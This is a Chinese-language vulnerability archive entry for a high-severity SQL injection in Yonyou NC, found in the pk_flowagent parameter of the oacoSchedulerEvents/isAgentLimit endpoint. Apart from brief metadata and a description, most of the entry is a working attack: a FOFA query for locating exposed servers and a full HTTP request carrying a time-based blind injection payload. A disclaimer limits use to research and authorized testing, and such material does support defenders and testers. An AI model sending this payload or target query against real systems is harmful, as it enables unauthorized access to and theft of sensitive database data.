---
title: 用友NC-oacoSchedulerEvents接口存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2024-06-14'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7275.html
biupoc_url: https://poc.biu.life/ti/md1hcwkwa-HrTmvi_QZkGWAB9LbcmWVVO86a3aw5Sx_xR1lxahJMu742HI8y4DDy4tNr1XJFlf83z4GKjya97kB14R-x2bLUZWSFUGpS7DphEg
references:
- https://www.ddpoc.com/DVB-2024-7275.html
---

# 用友NC-oacoSchedulerEvents接口存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/md1hcwkwa-HrTmvi_QZkGWAB9LbcmWVVO86a3aw5Sx_xR1lxahJMu742HI8y4DDy4tNr1XJFlf83z4GKjya97kB14R-x2bLUZWSFUGpS7DphEg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2024-06-14
- **PoC 状态**：Public

## 描述

用友NC存在SQL注入漏洞，该漏洞源于/portal/pt/oacoSchedulerEvents/isAgentLimit接口中的pk_flowagent参数存在sql注入漏洞，攻击者可通过该漏洞获取数据库敏感数据。

## PoC

```http
## 用友NC-oacoSchedulerEvents接口存在sql注入漏洞



用友NC存在SQL注入漏洞，该漏洞源于/portal/pt/oacoSchedulerEvents/isAgentLimit接口中的pk_flowagent参数存在sql注入漏洞，攻击者可通过该漏洞获取数据库敏感数据。



## fofa



```

app="用友-UFIDA-NC"

```



## poc



```

GET /portal/pt/oacoSchedulerEvents/isAgentLimit?pageId=login&pk_flowagent=1'waitfor+delay+'0:0:5'-- HTTP/1.1

Host: 

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Accept-Encoding: gzip, deflate, br

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```
```

独立文件：[`pocs/2024/2024_用友nc-oacoschedulerevents接口存在sql注入漏洞.http`](../../pocs/2024/2024_用友nc-oacoschedulerevents接口存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7275.html
